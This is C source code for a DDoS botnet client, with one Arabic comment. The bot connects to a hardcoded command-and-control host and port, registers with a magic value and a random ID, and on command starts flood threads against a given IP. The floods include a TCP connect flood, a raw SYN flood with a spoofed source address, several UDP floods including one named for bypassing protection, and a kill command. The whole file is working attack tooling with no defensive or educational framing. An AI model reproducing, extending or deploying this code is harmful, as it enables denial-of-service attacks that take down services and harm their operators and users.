#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <netinet/udp.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <signal.h>
#include <errno.h>

// حط هنا IP جهازك الحقيقي (تجيبه من أمر ip addr)
#define C2_IP "mbgb95p9.free.tryportwarp.cc"
#define C2_PORT 14675
#define MAGIC 0xDEADC0DE

typedef struct { char ip[32]; int port; int time; } target_t;

// ... (باقي دوال الهجوم method_tcp, etc. نفس ما هي بدون تغيير) ...
void *method_tcp(void *arg) {
    target_t *t = (target_t *)arg;
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) { free(t); return NULL; }
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET; addr.sin_port = htons(t->port);
    inet_pton(AF_INET, t->ip, &addr.sin_addr);
    char *buf = malloc(64000); 
    if (buf) {
        memset(buf, 0x41, 64000);
        time_t end = time(NULL) + t->time;
        while (time(NULL) < end) {
            if (connect(s, (struct sockaddr*)&addr, sizeof(addr)) == 0) {
                send(s, buf, 64000, MSG_NOSIGNAL);
                close(s); s = socket(AF_INET, SOCK_STREAM, 0);
                if (s < 0) break;
            }
        }
        free(buf);
    }
    if (s >= 0) close(s); 
    free(t); return NULL;
}

void *method_tcp_syn(void *arg) {
    target_t *t = (target_t *)arg;
    int s = socket(AF_INET, SOCK_RAW, IPPROTO_TCP);
    if (s < 0) { free(t); return NULL; }
    int one = 1;
    setsockopt(s, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET; addr.sin_port = htons(t->port);
    inet_pton(AF_INET, t->ip, &addr.sin_addr);
    char pkt[40]; memset(pkt, 0, sizeof(pkt));
    struct iphdr *iph = (struct iphdr *)pkt;
    struct tcphdr *tcph = (struct tcphdr *)(pkt + 20);
    iph->version = 4; iph->ihl = 5; iph->tot_len = htons(40);
    iph->protocol = IPPROTO_TCP; iph->saddr = inet_addr("1.1.1.1"); iph->daddr = addr.sin_addr.s_addr;
    tcph->dest = htons(t->port); tcph->syn = 1;
    time_t end = time(NULL) + t->time;
    while (time(NULL) < end) {
        tcph->source = htons(rand() % 65535); tcph->seq = rand();
        sendto(s, pkt, sizeof(pkt), 0, (struct sockaddr*)&addr, sizeof(addr));
    }
    close(s); free(t); return NULL;
}

void *method_ovh(void *arg) {
    target_t *t = (target_t *)arg;
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) { free(t); return NULL; }
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET; addr.sin_port = htons(t->port);
    inet_pton(AF_INET, t->ip, &addr.sin_addr);
    char pkt[1024]; memset(pkt, 0x42, sizeof(pkt));
    time_t end = time(NULL) + t->time;
    while (time(NULL) < end) sendto(s, pkt, sizeof(pkt), 0, (struct sockaddr*)&addr, sizeof(addr));
    close(s); free(t); return NULL;
}

void *method_udp_big(void *arg) {
    target_t *t = (target_t *)arg;
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) { free(t); return NULL; }
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET; addr.sin_port = htons(t->port);
    inet_pton(AF_INET, t->ip, &addr.sin_addr);
    char *pkt = malloc(65000); 
    if (pkt) {
        memset(pkt, 0x43, 65000);
        time_t end = time(NULL) + t->time;
        while (time(NULL) < end) sendto(s, pkt, 65000, 0, (struct sockaddr*)&addr, sizeof(addr));
        free(pkt);
    }
    close(s); free(t); return NULL;
}

void *method_udp_bypass(void *arg) {
    target_t *t = (target_t *)arg;
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) { free(t); return NULL; }
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET; addr.sin_port = htons(t->port);
    inet_pton(AF_INET, t->ip, &addr.sin_addr);
    char pkt[64]; memset(pkt, 0x44, sizeof(pkt));
    time_t end = time(NULL) + t->time;
    while (time(NULL) < end) sendto(s, pkt, sizeof(pkt), 0, (struct sockaddr*)&addr, sizeof(addr));
    close(s); free(t); return NULL;
}

void *method_udp_pps(void *arg) {
    target_t *t = (target_t *)arg;
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) { free(t); return NULL; }
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET; addr.sin_port = htons(t->port);
    inet_pton(AF_INET, t->ip, &addr.sin_addr);
    char pkt[21]; memset(pkt, 0x45, sizeof(pkt));
    time_t end = time(NULL) + t->time;
    while (time(NULL) < end) sendto(s, pkt, sizeof(pkt), 0, (struct sockaddr*)&addr, sizeof(addr));
    close(s); free(t); return NULL;
}

int main() {
    char id[33];
    int fd = open("/dev/urandom", O_RDONLY); unsigned char b[16]; read(fd, b, 16); close(fd);
    for (int i=0; i<16; i++) sprintf(id + i*2, "%02x", b[i]);

    printf("[*] Bot started. ID: %s\n", id);
    printf("[*] Attempting to connect to %s:%d...\n", C2_IP, C2_PORT);
    fflush(stdout);

    while (1) {
        int sock = socket(AF_INET, SOCK_STREAM, 0);
        if (sock < 0) { 
            printf("[-] Socket creation failed: %s\n", strerror(errno)); 
            fflush(stdout);
            sleep(5); continue; 
        }

        struct sockaddr_in c2 = {0}; 
        c2.sin_family = AF_INET; 
        c2.sin_port = htons(C2_PORT); 
        inet_pton(AF_INET, C2_IP, &c2.sin_addr);
        
        if (connect(sock, (struct sockaddr*)&c2, sizeof(c2)) < 0) { 
            printf("[-] Connection failed: %s\n", strerror(errno)); 
            fflush(stdout);
            sleep(5); 
            close(sock);
            continue; 
        }

        printf("[+] SUCCESS: Connected to C2!\n");
        fflush(stdout);

        unsigned char h[36]; *(uint32_t*)h = htonl(MAGIC); memcpy(h+4, id, 32); send(sock, h, 36, 0);

        while (1) {
            unsigned char hdr[9];
            if (recv(sock, hdr, 9, 0) <= 0) break;
            if (ntohl(*(uint32_t*)hdr) != MAGIC) break;
            
            unsigned char cmd = hdr[4];
            if (cmd == 0x11) {
                unsigned char payload[100];
                int len = recv(sock, payload, sizeof(payload)-1, 0);
                if (len <= 0) break;
                payload[len] = 0;
                
                char method[16], ip[32]; int port, time;
                if (sscanf((char*)payload, "%s %s %d %d", method, ip, &port, &time) == 4) {
                    target_t *t = malloc(sizeof(target_t));
                    strncpy(t->ip, ip, 31); t->port = port; t->time = time;
                    pthread_t th;
                    if (strcmp(method, "tcp") == 0) pthread_create(&th, NULL, method_tcp, t);
                    else if (strcmp(method, "tcpsyn") == 0) pthread_create(&th, NULL, method_tcp_syn, t);
                    else if (strcmp(method, "ovh") == 0) pthread_create(&th, NULL, method_ovh, t);
                    else if (strcmp(method, "udpbig") == 0) pthread_create(&th, NULL, method_udp_big, t);
                    else if (strcmp(method, "udpbypass") == 0) pthread_create(&th, NULL, method_udp_bypass, t);
                    else if (strcmp(method, "udppps") == 0) pthread_create(&th, NULL, method_udp_pps, t);
                    else { free(t); }
                    if (th) pthread_detach(th);
                }
            } else if (cmd == 0x20) {
                exit(0);
            }
        }
        printf("[-] Disconnected from C2. Reconnecting...\n");
        fflush(stdout);
        close(sock); sleep(5);
    }
}